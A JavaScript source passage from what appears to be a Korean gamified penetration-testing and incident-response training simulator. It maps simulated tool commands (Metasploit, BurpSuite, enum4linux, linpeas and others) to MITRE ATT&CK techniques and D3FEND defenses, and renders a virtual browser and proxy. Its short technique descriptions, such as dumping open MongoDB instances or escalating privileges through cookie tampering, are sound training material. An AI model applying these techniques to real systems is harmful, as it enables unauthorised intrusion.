  tshark: { tag: 'T1040', title: '패킷 분석', desc: 'tshark로 패킷을 분석했어요. 디스플레이 필터(-Y)로 특정 프로토콜만 골라볼 수 있습니다.' },
  burpsuite: { tag: 'T1557', title: 'HTTP 프록시 가로채기', desc: 'BurpSuite로 HTTP 요청을 가로채 쿠키를 변조했어요. 세션 쿠키 조작으로 권한 상승이 가능합니다.' },
  skipfish: { tag: 'T1595.002', title: '웹앱 취약점 스캔', desc: 'Skipfish로 웹 앱을 능동 크롤링하며 OWASP Top 10 취약점을 탐지했어요.' },
  msfconsole: { tag: 'T1203', title: '익스플로잇 프레임워크', desc: 'Metasploit으로 취약점 익스플로잇을 실행했어요. exploit+payload 조합으로 원격 코드 실행이 가능합니다.' },
  mongo: { tag: 'T1190', title: 'NoSQL 무인증 접근', desc: '인증 없이 열린 MongoDB에 접속해 데이터를 덤프했어요.' },
  mongosh: { tag: 'T1190', title: 'NoSQL 무인증 접근', desc: '인증 없이 열린 MongoDB에 접속해 데이터를 덤프했어요.' },
  ldapsearch: { tag: 'T1087.002', title: 'LDAP 사용자 열거', desc: '익명 바인딩이 허용된 LDAP에서 계정을 열거했어요.' },
  dig: { tag: 'T1596.001', title: 'DNS 정찰', desc: 'dig으로 DNS를 조회했어요. axfr로 zone transfer 시 내부 호스트가 통째로 노출됩니다.' },
  'snmp-check': { tag: 'T1046', title: 'SNMP 열거', desc: 'SNMP community string으로 시스템·계정 정보를 수집했어요.' },
  snmpwalk: { tag: 'T1046', title: 'SNMP 열거', desc: 'snmpwalk으로 SNMP 트리를 열거했어요.' },
  enum4linux: { tag: 'T1087', title: 'SMB 열거', desc: 'enum4linux로 SMB 사용자·공유를 열거했어요.' },
  linpeas: { tag: 'T1083', title: '권한상승 정찰', desc: 'linpeas로 로컬 권한상승 벡터(SUID·cron·설정)를 자동 탐색했어요.' },
  crontab: { tag: 'T1053.003', title: 'Cron 점검', desc: 'crontab -l로 예약 작업을 확인했어요 — 쓰기 가능한 root cron은 권한상승·지속성 벡터입니다.' },
};
// ── ATT&CK(T-id) → D3FEND 방어 대책 매핑 ──
const D3FEND = (() => {
  const NTA = { id: 'D3-NTA', nm: '네트워크 트래픽 분석', ds: '스캔·열거·C2 트래픽을 IDS로 탐지하고 외부 노출을 최소화한다.' };
  const OTF = { id: 'D3-OTF', nm: '아웃바운드 트래픽 필터링', ds: 'DLP·대용량 egress 탐지로 데이터 반출을 차단한다.' };
  const ET = { id: 'D3-ET', nm: '암호화 전송', ds: '평문 프로토콜 폐기·TLS, 쿠키 Secure/HttpOnly/SameSite로 가로채기를 막는다.' };
  const PH = { id: 'D3-PH', nm: '플랫폼 강화', ds: '최소 권한·SUID/capability 감사·커널 패치로 로컬 권한상승을 차단한다.' };
  const CH = { id: 'D3-CH', nm: '자격증명 강화', ds: '평문 비밀 제거·비밀 금고(Vault)화·토큰 단기 만료, 강한 서명키.' };
  const MFA = { id: 'D3-MFA', nm: '다중 인증', ds: 'MFA·계정 잠금·로그인 속도 제한으로 대입·스터핑을 차단한다.' };
  const ACH = { id: 'D3-ACH', nm: '앱 구성 강화', ds: '입력 검증·Prepared Statement·WAF·패치로 주입·익스플로잇을 차단한다(근본).' };
  const UBA = { id: 'D3-UBA', nm: '사용자 행위 분석', ds: '이상 로그인·계정 열거·횡이동을 탐지하고 세그먼트를 격리한다.' };
  const FAPA = { id: 'D3-FAPA', nm: '파일 접근 패턴 분석', ds: '민감 파일·경로 접근을 탐지하고 소유자·권한을 최소화한다.' };
  const DNSTA = { id: 'D3-DNSTA', nm: 'DNS 트래픽 분석', ds: 'zone transfer를 특정 IP로 제한하고 TSIG 인증을 적용한다.' };
  const EAL = { id: 'D3-EAL', nm: '실행 허용목록', ds: '실행 전 검토·화이트리스트·실행 권한 제한으로 악성 실행을 막는다.' };
  const FH = { id: 'D3-FH', nm: '파일 무결성 검증', ds: '해시·서명 검증으로 위장·변조 파일을 식별한다.' };
  return {
    T1595: NTA, T1046: NTA, T1589: NTA, T1590: NTA, T1071: NTA, T1135: NTA,
    T1596: DNSTA, T1087: UBA, T1078: UBA, T1021: UBA, T1083: FAPA, T1222: FAPA, T1136: FAPA,
    T1552: CH, T1550: CH, T1134: CH, T1003: PH, T1548: PH, T1053: PH, T1611: PH, T1068: PH,
    T1056: PH, T1113: PH, T1574: PH, T1190: ACH, T1505: ACH, T1588: ACH, T1203: ACH,
    T1005: OTF, T1041: OTF, T1105: OTF, T1110: MFA, T1040: ET, T1557: ET, T1539: ET,
    T1566: UBA, T1204: EAL, T1036: FH,
    T1133: { id: 'D3-ITF', nm: '인바운드 트래픽 필터링', ds: '노출된 원격 서비스를 제로트러스트(ACL·VPN)로 비공개화하고 공개 노출을 없앤다.' },
    _: { id: 'D3-PH', nm: '플랫폼 강화', ds: '최소 권한·패치·모니터링으로 공격 표면을 줄인다.' },
  };
})();
function d3fendFor(tid) { if (!tid) return D3FEND._; const t = String(tid); return D3FEND[t] || D3FEND[t.split('.')[0]] || D3FEND._; }
// 사건 유형 → 공격 ATT&CK 벡터(방패 AAR용)
const IR_ATTACK = {
  sqli: [{ id: 'T1190', nm: 'SQL Injection' }, { id: 'T1005', nm: '데이터 수집' }, { id: 'T1041', nm: 'C2 경유 반출' }],
  cookie: [{ id: 'T1539', nm: '세션 쿠키 탈취' }, { id: 'T1557', nm: '중간자 가로채기' }, { id: 'T1078', nm: '유효 계정' }],
  bac: [{ id: 'T1190', nm: '공개 앱 악용(권한우회)' }, { id: 'T1548', nm: '권한 상승' }, { id: 'T1005', nm: '데이터 수집' }],
  credstuff: [{ id: 'T1110', nm: '크리덴셜 스터핑' }, { id: 'T1133', nm: '노출된 원격 서비스' }, { id: 'T1078', nm: '유효 계정' }],
  multivector: [{ id: 'T1190', nm: 'SQL Injection' }, { id: 'T1110', nm: '크리덴셜 스터핑' }, { id: 'T1133', nm: '노출된 원격 서비스' }, { id: 'T1041', nm: 'C2 경유 반출' }],
};
// 놓친 탐지(창): 남긴 소음·탐지 여부로 블루가 잡았을 흔적을 도출. (순수 함수)
function aarRedMissed(st) {
  const out = [], det = { nmap: 'IDS 포트스캔 경보', masscan: 'IDS 대량 스캔 경보', hydra: '인증 무차별 대입 알람(fail2ban)', medusa: '인증 무차별 대입 알람', ncrack: '인증 무차별 대입 알람', sqlmap: 'WAF SQLi 시그니처', nikto: 'WAF/웹 스캐너 탐지', gobuster: '웹 접근 폭주(404 급증)', dirb: '웹 접근 폭주(404 급증)', wpscan: 'WAF 스캐너 탐지', hping3: '비정상 패킷 탐지', snmpwalk: 'SNMP 접근 로그', 'snmp-check': 'SNMP 접근 로그', enum4linux: 'SMB 열거 로그' };
  (st.noisyUsed || []).forEach(u => { if (det[u.c]) out.push(`${u.c} → ${det[u.c]} (소음 ${u.w})`); });
  if (st.detected) out.unshift('🔴 방패에 탐지됨 — 흔적을 너무 많이 남겼어요. 더 조용한 경로(targeted 열거, -T2, 수동 요청)로 바꾸세요.');
  else if ((st.noise || 0) >= 4) out.push('⚠️ 소음이 누적됐어요 — 조금만 더 시끄러웠으면 추적이 시작됩니다. 능동 스캔을 줄이세요.');
  else out.push('👍 비교적 조용히 침투 — 탐지 흔적이 적었습니다.');
  if (st.usedHint) out.push('💡 힌트를 사용했어요 — 실전에서는 정찰·열거로 스스로 벡터를 찾는 연습을 권장합니다.');
  return out;
}
// 개선점(방패): dwell·오탐·엣지전용·가용성·상관 누락. (순수 함수)
function aarBlueMissed(st) {
  const out = []; let neg = 0;
  if (st.dwell != null && st.threshold != null) out.push(st.dwell <= st.threshold ? `⏱ 체류 시간 ${st.dwell}s — 신속 탐지(기준 ${st.threshold}s 이내).` : (neg++, `🔴 체류 시간 ${st.dwell}s — 탐지가 늦었어요(기준 ${st.threshold}s). 더 빨리 식별하면 피해를 줄입니다.`));
  if (st.fp > 0) { neg++; out.push(`🚨 오탐 ${st.fp}회 — 정상 신호를 공격으로 분류했어요. 내용을 더 살펴 공격만 분류하세요.`); }
  if (st.edgeOnly && !st.rootDone) { neg++; out.push('🧱 엣지 차단만 했어요 — 근본 원인(root)을 고치지 않으면 공격자가 우회·재침투합니다.'); }
  if (!st.rootDone) { neg++; out.push('🩹 근본 원인 미해결 — 재발을 막으려면 root 대책(코드 패치·정책·MFA 등)을 적용하세요.'); }
  if ((st.availability != null) && st.availability < 100) { neg++; out.push(`📉 가용성 ${st.availability}% — 과차단으로 정상 사용자에 영향. 정밀하게 겨냥하세요.`); }
  if (st.missingCorr && st.missingCorr.length) { neg++; out.push(`🔗 미수집 상관 소스: ${st.missingCorr.join('·')} — 교차검증을 완료하면 오탐 없이 확신할 수 있어요.`); }
  if (st.untriaged > 0) { neg++; out.push(`🔍 미분류 공격 신호 ${st.untriaged}건 — 놓친 라인이 있어요.`); }
  if (!neg) out.push('🏆 완벽한 대응 — 신속 식별·무오탐·근본 봉쇄·무중단.');
  return out;
}
function buildAAR() {
  try {
    if (!M || !M.def) return '';
    const atkName = id => { try { for (const k in ATTACK) if (ATTACK[k].id === id) return ATTACK[k].nm; } catch (e) {} return ''; };
    const d3row = tid => { const d = d3fendFor(tid); return `<div class="aar-step"><b>${esc(tid)}${atkName(tid) ? ' · ' + esc(atkName(tid)) : ''}</b><span class="att d3">${esc(d.id)}</span><p><b>${esc(d.nm)}</b> — ${esc(d.ds)}</p></div>`; };
    const mmss = sec => Math.floor(sec / 60) + ':' + String(Math.max(0, sec | 0) % 60).padStart(2, '0');
    const sect = (t, body) => body ? `<div class="aar-sec"><h4>${t}</h4>${body}</div>` : '';

    if (M.def.side === 'blue' && M.ir) {
      // ── 방패 AAR ──
      const ir = M.ir, type = ir.type, log = ir.aarLog || [];
      const ICON = { triage: '🔍', fp: '⚠️', contain: '🛡️', corr: '🔗', adapt: '🤖' };
      let tl = log.map(e => `<div class="aar-tl"><span class="aar-t">${mmss((e.tick || 0) / 10)}</span><span class="aar-k">${ICON[e.kind] || '•'}</span><span class="aar-l">${esc(e.label)}</span></div>`).join('');
      if (!tl) tl = '<p class="aar-empty">기록된 대응 이벤트가 없어요.</p>';
      const vecs = IR_ATTACK[type] || [{ id: 'T1190', nm: '공개 앱 악용' }];
      const atkHtml = vecs.map(v => `<div class="aar-step"><b>${esc(v.nm)}</b><span class="att">${esc(v.id)}</span></div>`).join('');
      const d3Html = [...new Set(vecs.map(v => v.id))].map(d3row).join('');
      const diff = (M.diff && M.diff.key) || 'normal';
      const threshold = { easy: 60, normal: 35, hard: 22 }[diff] || 35;
      const missingCorr = ir.corr ? [...ir.corr.need].filter(x => !ir.corr.got.has(x)) : [];
      let untriaged = 0; try { untriaged = document.querySelectorAll('#slog .sline[data-truth="a"]:not([data-t])').length; } catch (e) {}
      const missed = aarBlueMissed({ dwell: irDwellSec(), threshold, fp: ir.fp, edgeOnly: irEdgeDone(), rootDone: irRootDone(), availability: Math.round(ir.availability), missingCorr, untriaged })
        .map(m => `<div class="aar-miss">${esc(m)}</div>`).join('');
      return sect('🧭 대응 타임라인', tl)
        + sect('🎯 공격 기법 (MITRE ATT&CK)', atkHtml)
        + sect('🛡️ 방어 대책 (MITRE D3FEND)', d3Html)
        + sect('🔎 놓친 탐지 · 개선점', missed);
    }

    // ── 창 AAR ──
    if (!M.hist || !M.hist.length) return '';
    const hist = M.hist, histT = M.histT || [];
    const tlSteps = [];
    const seen = new Set();
    hist.forEach((h, i) => {
      const c = String(h).trim().split(/\s+/)[0].toLowerCase();
      const db = AAR_DB[c]; if (!db) return;
      const t = histT[i] != null ? fmtTime(histT[i]) : '';
      tlSteps.push(`<div class="aar-tl"><span class="aar-t">${esc(t)}</span><span class="aar-k">⌨️</span><span class="aar-l"><b>${esc(db.title)}</b> <span class="att">${esc(db.tag)}</span><br>${esc(db.desc)}</span></div>`);
      seen.add(db.tag);
    });
    // def.chain(ATT&CK 키) → id 추가
    const chainTids = [];
    (M.def.chain || []).forEach(k => { const a = ATTACK[k]; if (a && a.id) chainTids.push(a.id); });
    const tids = [...new Set([...seen, ...chainTids])];
    const d3Html = tids.length ? tids.map(d3row).join('') : '';
    const tlHtml = tlSteps.length ? tlSteps.join('') : '<p class="aar-empty">기록된 명령이 없어요.</p>';
    // 놓친 탐지(소음/탐지)
    const noisyUsed = [];
    const seenCmd = new Set();
    hist.forEach(h => { const c = String(h).trim().split(/\s+/)[0].toLowerCase(); if (seenCmd.has(c)) return; seenCmd.add(c); const w = NOISE_WEIGHTS[c]; if (w >= 5) noisyUsed.push({ c, w }); });
    const missed = aarRedMissed({ noisyUsed, detected: !!M.detected, noise: M.noise || 0, usedHint: !!M.usedHint })
      .map(m => `<div class="aar-miss">${esc(m)}</div>`).join('');
    if (!tlSteps.length && !tids.length) return '';
    return sect('🧭 공격 타임라인', tlHtml)
      + sect('🛡️ 방어 대책 (MITRE D3FEND)', d3Html)
      + sect('🔎 놓친 탐지 · 개선점', missed);
  } catch (e) { return ''; }
}
function finishMission(seal, title, sub, drops, lesson, lost, stats, lessonLabel) {
  logRun(lost ? 'lose' : 'win'); stopTimer(); byId('rSeal').textContent = seal; byId('rTitle').textContent = title; byId('rSub').textContent = sub; byId('rStats').textContent = stats || '';
  byId('rDrops').innerHTML = drops.map(d => `<div class="drop"><span class="di">${d.di}</span><span><b>${esc(d.b)}</b><span>${esc(d.s)}</span></span></div>`).join('');
  byId('rLesson').innerHTML = (lesson && typeof lesson === 'string') ? `<b>${lessonLabel || '배운 것'}</b> · ${esc(lesson)}` : '';
  const aar = buildAAR(); byId('aarBody').innerHTML = aar; byId('rAAR').hidden = !aar;
  const def = M.def, wasPvp = PVP.on || (!PVP.on && PVP.seed), chain = !wasPvp && !lost && def.random && !def.daily && !def.challenge;
  byId('rChain').innerHTML = chainHtml(def.chain); byId('rChain').hidden = !def.chain || wasPvp;
  byId('rNext').textContent = wasPvp ? '로비로' : lost ? '다시 도전' : chain ? '다음 사건 ▶' : '다음 작전 ▶';
  byId('rNext').onclick = () => { byId('result').hidden = true; if (wasPvp) { pvpEnd(); openLobby(); } else if (lost) { funnelRestart('retry'); stopMission(); pending = def; beginMission(); } else if (chain) { funnelRestart('next'); def.side === 'blue' ? startBlueRandom('new') : startRandom('new'); } else openLobby(); };
  byId('rLobby').onclick = () => { byId('result').hidden = true; openLobby(); };
  byId('rShare').hidden = !def.challenge; if (def.challenge) { const txt = challengeShare(lost, stats || ''); byId('rShare').onclick = () => copyText(txt, '결과를 복사했어요 — 도전장 주인에게 보내 보세요'); }
  // 모드 연결: 시즌2 사건은 "이 상황을 대전으로"(아레나 빠른 한 판) 제공, 기록 보기는 공통. 선택적·비파괴.
  const _s2 = !!(M && M.s2);
  const _ra = byId('rArena'); if (_ra) { _ra.hidden = !_s2; _ra.onclick = () => { try { location.href = 'arena.html?quick=1'; } catch (e) {} }; }
  const _rr = byId('rRec'); if (_rr) { _rr.hidden = false; _rr.onclick = () => { byId('result').hidden = true; openRec(); }; }
  byId('result').hidden = false; if (lost) SFX.lose(); else { SFX.win(); confetti(); } renderHud(); persist();
  ['winFiles', 'winTerm', 'winSoc', 'winNet', 'winBurp', 'winShark', 'winBrowser', 'winZap', 'winSkip', 'winMsf', 'hintBox'].forEach(id => byId(id).hidden = true); syncDock(); byId('dragonBg').classList.remove('on'); document.querySelectorAll('.win.maximized').forEach(w => w.classList.remove('maximized'));
}

/* ───────── 창(윈도) 열고 닫기 · 끌어 옮기기 · 독 상태 ───────── */
let zTop = 12;
const NARROW = () => { try { return window.matchMedia('(max-width:760px)').matches; } catch (e) { return false; } };
// 작은 화면: 창을 전체화면으로. 한 번에 하나만 전체화면이라 도구 전환이 곧 화면 교체가 된다.
function setMax(id, on) {
  const w = byId(id); if (!w) return;
  if (on) document.querySelectorAll('.win.maximized').forEach(x => { if (x !== w) { x.classList.remove('maximized'); const b = x.querySelector('.wmax'); if (b) b.textContent = '□'; } });
  w.classList.toggle('maximized', on); const btn = w.querySelector('.wmax'); if (btn) btn.textContent = on ? '❐' : '□';
}
function openWin(id) { byId(id).hidden = false; raise(byId(id)); if (NARROW()) setMax(id, true); syncDock(); if (id === 'winTerm') focusTin(); }
function raise(w) { if (++zTop > 27) { document.querySelectorAll('.win').forEach(x => x.style.zIndex = ''); zTop = 13; } w.style.zIndex = zTop; }
function resetWins() { document.querySelectorAll('.win').forEach(w => w.removeAttribute('style')); zTop = 12; applyTermSize(); }
// 터미널 창 크기 조절 — 기본 크기가 최소, 모서리를 끌어 늘리고 줄인다(크기는 이 브라우저에 기억)
const TERM_SIZE = 'ss_term_size';
const termMin = () => ({ w: Math.min(470, innerWidth - 24), h: Math.min(430, innerHeight - 190) });
const clampN = (v, a, b) => Math.max(a, Math.min(v, b));
function applyTermSize() {
  const w = byId('winTerm'); if (innerWidth <= 760) return; let s = null;
  try { s = JSON.parse(localStorage.getItem(TERM_SIZE)); } catch (e) {}
  if (!s || !Number.isFinite(s.w) || !Number.isFinite(s.h)) return;
  const mn = termMin(); w.style.width = clampN(s.w, mn.w, innerWidth - 28) + 'px'; w.style.height = clampN(s.h, mn.h, innerHeight - 152) + 'px';
}
function resetTermSize() { const w = byId('winTerm'); ['width', 'height', 'left', 'top', 'right', 'bottom', 'transform'].forEach(k => w.style.removeProperty(k)); try { localStorage.removeItem(TERM_SIZE); } catch (e) {} }
(function initTermResize() {
  const w = byId('winTerm');
  w.querySelectorAll('.rz').forEach(g => {
    let st = null;
    g.addEventListener('pointerdown', e => {
      if (innerWidth <= 760) return; e.preventDefault(); e.stopPropagation();
      const r = w.getBoundingClientRect(); const hud = byId('mhud'), hr = hud.hidden ? null : hud.getBoundingClientRect(); // 왼쪽으로 늘릴 때 임무 HUD를 덮지 않게
      st = { x: e.clientX, y: e.clientY, l: r.left, t: r.top, w: r.width, h: r.height, tl: g.classList.contains('tl'), minL: Math.min(r.left, hr ? hr.right + 8 : 8) };
      Object.assign(w.style, { left: r.left + 'px', top: r.top + 'px', width: r.width + 'px', height: r.height + 'px', right: 'auto', bottom: 'auto', transform: 'none' });
      g.setPointerCapture(e.pointerId); w.classList.add('drag'); raise(w);
    });
    g.addEventListener('pointermove', e => {
      if (!st) return; const mn = termMin(), dx = e.clientX - st.x, dy = e.clientY - st.y; let l = st.l, t = st.t, W, H;
      if (st.tl) { W = clampN(st.w - dx, mn.w, st.l + st.w - st.minL); H = clampN(st.h - dy, mn.h, st.t + st.h - 56); l = st.l + st.w - W; t = st.t + st.h - H; }
      else { W = clampN(st.w + dx, mn.w, innerWidth - 8 - st.l); H = clampN(st.h + dy, mn.h, innerHeight - 96 - st.t); }
      Object.assign(w.style, { left: l + 'px', top: t + 'px', width: W + 'px', height: H + 'px' });
    });
    const end = () => { if (!st) return; st = null; w.classList.remove('drag'); const r = w.getBoundingClientRect(); try { localStorage.setItem(TERM_SIZE, JSON.stringify({ w: Math.round(r.width), h: Math.round(r.height) })); } catch (e) {} };
    ['pointerup', 'pointercancel'].forEach(ev => g.addEventListener(ev, end));
    g.addEventListener('dblclick', () => { resetTermSize(); byId('tin').focus(); });
  });
  addEventListener('resize', () => { // 창이 작아지면 터미널이 화면 밖으로 나가지 않게
    if (!w.style.width || innerWidth <= 760) return; const mn = termMin(), r = w.getBoundingClientRect();
    const W = clampN(r.width, mn.w, innerWidth - 16), H = clampN(r.height, mn.h, innerHeight - 152);
    w.style.width = W + 'px'; w.style.height = H + 'px';
    if (w.style.left) { w.style.left = clampN(r.left, 8, innerWidth - 8 - W) + 'px'; w.style.top = clampN(r.top, 56, innerHeight - 96 - H) + 'px'; }
  });
})();
document.querySelectorAll('.win').forEach(w => { // 제목 줄을 잡고 끌면 창이 움직인다(넓은 화면에서만)
  const h = w.querySelector('header'); let d = null;
  w.addEventListener('pointerdown', () => raise(w));
  h.addEventListener('pointerdown', e => { if (e.target.closest('.x') || innerWidth <= 760) return; const r = w.getBoundingClientRect(); d = { dx: e.clientX - r.left, dy: e.clientY - r.top }; h.setPointerCapture(e.pointerId); w.classList.add('drag'); });
  h.addEventListener('pointermove', e => { if (!d) return; const x = Math.max(-200, Math.min(innerWidth - 90, e.clientX - d.dx)), y = Math.max(48, Math.min(innerHeight - 44, e.clientY - d.dy)); Object.assign(w.style, { left: x + 'px', top: y + 'px', right: 'auto', bottom: 'auto', transform: 'none' }); });
  ['pointerup', 'pointercancel'].forEach(ev => h.addEventListener(ev, () => { d = null; w.classList.remove('drag'); }));
});
function syncDock() { byId('openFiles').classList.toggle('on', !byId('winFiles').hidden); byId('openTerm').classList.toggle('on', !byId('winTerm').hidden); byId('openSoc').classList.toggle('on', !byId('winSoc').hidden); byId('openNet').classList.toggle('on', !byId('winNet').hidden); byId('openBurp').classList.toggle('on', !byId('winBurp').hidden); byId('openShark').classList.toggle('on', !byId('winShark').hidden); byId('openBrowser').classList.toggle('on', !byId('winBrowser').hidden); byId('openZap').classList.toggle('on', !byId('winZap').hidden); byId('openSkip').classList.toggle('on', !byId('winSkip').hidden); byId('openMsf').classList.toggle('on', !byId('winMsf').hidden); }
byId('openFiles').addEventListener('click', () => { const w = byId('winFiles'); SFX.blip(); if (w.hidden) { openWin('winFiles'); renderFiles(M.pwd || '/'); } else { w.hidden = true; syncDock(); } });
byId('openTerm').addEventListener('click', () => { const w = byId('winTerm'); SFX.blip(); if (w.hidden) openWin('winTerm'); else { w.hidden = true; syncDock(); } });
byId('openSoc').addEventListener('click', () => { const w = byId('winSoc'); SFX.blip(); if (w.hidden) openWin('winSoc'); else { w.hidden = true; syncDock(); } });
byId('openNet').addEventListener('click', () => { const w = byId('winNet'); SFX.blip(); if (w.hidden) { openWin('winNet'); if (M && M.net) { renderNet(M.net); updateNet(); } } else { w.hidden = true; syncDock(); } });
byId('openBurp').addEventListener('click', () => { const w = byId('winBurp'); SFX.blip(); if (w.hidden) { openWin('winBurp'); renderBurp(); } else { w.hidden = true; syncDock(); } });
byId('openShark').addEventListener('click', () => { const w = byId('winShark'); SFX.blip(); if (w.hidden) { openWin('winShark'); renderShark(); } else { w.hidden = true; syncDock(); } });
byId('openZap').addEventListener('click', () => { const w = byId('winZap'); SFX.blip(); if (w.hidden) { openWin('winZap'); renderZap(); } else { w.hidden = true; syncDock(); } });
byId('openSkip').addEventListener('click', () => { const w = byId('winSkip'); SFX.blip(); if (w.hidden) { openWin('winSkip'); } else { w.hidden = true; syncDock(); } });
byId('openMsf').addEventListener('click', () => { const w = byId('winMsf'); SFX.blip(); if (w.hidden) { openWin('winMsf'); msfInit(); } else { w.hidden = true; syncDock(); } });
byId('openBrowser').addEventListener('click', () => { const w = byId('winBrowser'); SFX.blip(); if (w.hidden) { openWin('winBrowser'); if (!brState.url) brNavigate('http://www.ubuntu-arena.com/'); } else { w.hidden = true; syncDock(); } });

/* ── 가상 브라우저 (Firefox ESR) 엔진 ── */
const brState = { url: '', hist: [], idx: -1, source: false };
function brLookup(url) { if (!M || !M.targetWeb) return null; return M.targetWeb[url] || M.targetWeb[url.replace(/\/$/, '')] || M.targetWeb[url + '/'] || null; }
function brResolve(href, base) {
  href = (href || '').trim(); base = base || brState.url || 'http://www.ubuntu-arena.com/';
  if (/^https?:\/\//i.test(href)) return href;
  if (/^(mailto:|tel:|javascript:|#)/i.test(href)) return href;
  const m = base.match(/^(https?:\/\/[^/]+)(\/.*)?$/i); const origin = m ? m[1] : 'http://www.ubuntu-arena.com';
  if (href.startsWith('/')) return origin + href;
  const path = m && m[2] ? m[2] : '/'; const dir = path.replace(/[^/]*$/, '');
  return origin + dir + href;
}
function brHighlight(escd) {
  // escd = already HTML-escaped source text
  return escd
    .replace(/(&lt;!--[\s\S]*?--&gt;)/g, '<span class="s-cmt">$1</span>')
    .replace(/(&lt;!doctype[^&]*&gt;)/gi, '<span class="s-doctype">$1</span>')
    .replace(/(&lt;\/?)([a-zA-Z0-9]+)/g, '$1<span class="s-tag">$2</span>')
    .replace(/([a-zA-Z-]+)=(&quot;[^&]*&quot;)/g, '<span class="s-atr">$1</span>=<span class="s-str">$2</span>');
}
function brRender() {
  const view = byId('brView'); if (!view) return;
  const page = brLookup(brState.url);
  byId('brUrl').value = brState.url;
  byId('brScheme').textContent = /^https:/i.test(brState.url) ? '🔒' : '⚠';
  byId('brBack').disabled = brState.idx <= 0;
  byId('brFwd').disabled = brState.idx >= brState.hist.length - 1;
  byId('brSrcToggle').classList.toggle('on', brState.source);
  if (!page) {
    view.innerHTML = `<div class="br-404"><div class="big">🦊</div><h2>서버에 연결할 수 없음</h2><p>${esc(brState.url)}<br>이 주소의 페이지를 찾을 수 없습니다 (DNS 조회 실패 또는 404).</p></div>`;
    byId('brTabTitle').textContent = '문제가 발생했습니다';
    byId('brStatus').textContent = brState.url + ' — 연결 실패';
    return;
  }
  const html = page.body || '';
  const ttl = (html.match(/<title>([^<]*)<\/title>/i) || [])[1] || brState.url;
  byId('brTabTitle').textContent = ttl;
  if (brState.source) {
    view.innerHTML = `<pre class="br-src">${brHighlight(esc(html))}</pre>`;
    byId('brStatus').textContent = '소스 보기: ' + brState.url;
  } else {
    const clean = html.replace(/<!doctype[^>]*>/gi, '').replace(/<script[\s\S]*?<\/script>/gi, '').replace(/<head[\s\S]*?<\/head>/gi, '').replace(/ on[a-z]+="[^"]*"/gi, '');
    view.innerHTML = `<div class="br-doc">${clean}</div>`;
    view.querySelectorAll('a[href]').forEach(a => a.addEventListener('click', e => {
      e.preventDefault(); const href = a.getAttribute('href');
      if (/^(mailto:|tel:|#)/i.test(href)) return;
      brNavigate(brResolve(href));
    }));
    view.querySelectorAll('form').forEach(f => f.addEventListener('submit', e => {
      e.preventDefault();
      const action = f.getAttribute('action') || brState.url; const method = (f.getAttribute('method') || 'GET').toUpperCase();
      let dest = brResolve(action);
      if (method === 'GET') { const qs = [...f.querySelectorAll('[name]')].map(i => encodeURIComponent(i.name) + '=' + encodeURIComponent(i.value || '')).join('&'); if (qs) dest += (dest.includes('?') ? '&' : '?') + qs; }
      byId('brStatus').textContent = method + ' ' + dest + ' — 폼 전송은 터미널(curl)에서 실제 공격으로 이어가세요';
      brNavigate(dest);
    }));
    byId('brStatus').textContent = '완료 — ' + brState.url;
  }
  view.scrollTop = 0;
}
function brNavigate(url, fromHist) {
  if (!url) return;
  url = url.replace(/\s+/g, '');
  if (!/^https?:\/\//i.test(url)) url = 'http://' + url.replace(/^\/+/, '');
  brState.url = url;
  if (!fromHist) { brState.hist = brState.hist.slice(0, brState.idx + 1); brState.hist.push(url); brState.idx = brState.hist.length - 1; }
  brRender();
}
byId('brBack').addEventListener('click', () => { if (brState.idx > 0) { brState.idx--; brState.url = brState.hist[brState.idx]; brRender(); } });
byId('brFwd').addEventListener('click', () => { if (brState.idx < brState.hist.length - 1) { brState.idx++; brState.url = brState.hist[brState.idx]; brRender(); } });
byId('brReload').addEventListener('click', () => brRender());
byId('brSrcToggle').addEventListener('click', () => { brState.source = !brState.source; brRender(); SFX.blip(); });
byId('brUrl').addEventListener('keydown', e => { if (e.key === 'Enter') { e.preventDefault(); brNavigate(byId('brUrl').value.trim()); } });

/* ── 최대화 버튼 ── */
document.querySelectorAll('.wmax').forEach(btn => btn.addEventListener('click', () => {
  const wid = btn.dataset.max; if (!wid) return;
  setMax(wid, !byId(wid).classList.contains('maximized')); SFX.blip();
}));

/* ── BurpSuite GUI ── */
byId('burpTabs').addEventListener('click', e => {
  const bt = e.target.dataset.bt; if (!bt) return;
  byId('burpTabs').querySelectorAll('.btab').forEach(b => b.classList.toggle('on', b.dataset.bt === bt));
  byId('burpProxy').hidden = bt !== 'proxy'; byId('burpHistory').hidden = bt !== 'history';
});
byId('burpToggle').addEventListener('click', () => {
  if (!M) return;
  if (!M.burpActive) { M.burpActive = true; out(`BurpSuite Proxy 가동 — GUI 창에서 Intercept를 켜세요.`, 'g'); }
  M.interceptOn = !M.interceptOn;
  if (!M.interceptOn) M.interceptedReq = null;
  renderBurp();
  out(`[Proxy] Intercept is ${M.interceptOn ? 'ON' : 'OFF'}`, 'g');
});
byId('burpForward').addEventListener('click', () => { if (!M || !M.interceptedReq) return; forwardReq(); });
byId('burpDrop').addEventListener('click', () => { if (!M || !M.interceptedReq) return; M.interceptedReq = null; out('[Proxy] 요청을 Drop 했습니다.', 'w'); renderBurp(); });

function renderBurp() {
  if (!M) return;
  const tog = byId('burpToggle');
  tog.textContent = `Intercept is ${M.interceptOn ? 'on' : 'off'}`;
  tog.classList.toggle('on', M.interceptOn);
  byId('burpForward').disabled = !M.interceptedReq;
  byId('burpDrop').disabled = !M.interceptedReq;
  const req = byId('burpReq');
  if (M.interceptedReq) {
    const ck = Object.entries(M.cookieJar).map(([k, v]) => `${k}=${v}`).join('; ');
    req.innerHTML = `<span class="b" style="color:var(--burp-accent)">${esc(M.interceptedReq.method)} ${esc(M.interceptedReq.url)} HTTP/1.1</span>\nHost: ubuntu-arena\nCookie: ${esc(ck)}\n`;
  } else {
    req.innerHTML = `<span class="burp-empty">${M.interceptOn ? '요청을 기다리는 중...' : '가로챈 요청이 없습니다'}</span>`;
  }
  const tbody = byId('burpCBody');
  tbody.innerHTML = Object.entries(M.cookieJar).map(([k, v]) =>
    `<tr><td>${esc(k)}</td><td><input class="cedit" value="${esc(v)}" data-ck="${esc(k)}"></td><td><button class="cset" data-ck="${esc(k)}" type="button">Set</button></td></tr>`
  ).join('') || '<tr><td colspan="3" style="color:var(--muted)">쿠키 없음</td></tr>';
  const hbody = byId('burpHBody');
  hbody.innerHTML = (M.httpHistory || []).map((h, i) =>
    `<tr><td>${i + 1}</td><td>${esc(h.method)}</td><td>${esc(h.url)}</td><td>${h.status}</td><td>${h.length}</td></tr>`
  ).join('') || '<tr><td colspan="5" style="color:var(--muted)">기록 없음</td></tr>';
}
byId('burpCookies').addEventListener('click', e => {
  const btn = e.target.closest('.cset'); if (!btn || !M) return;
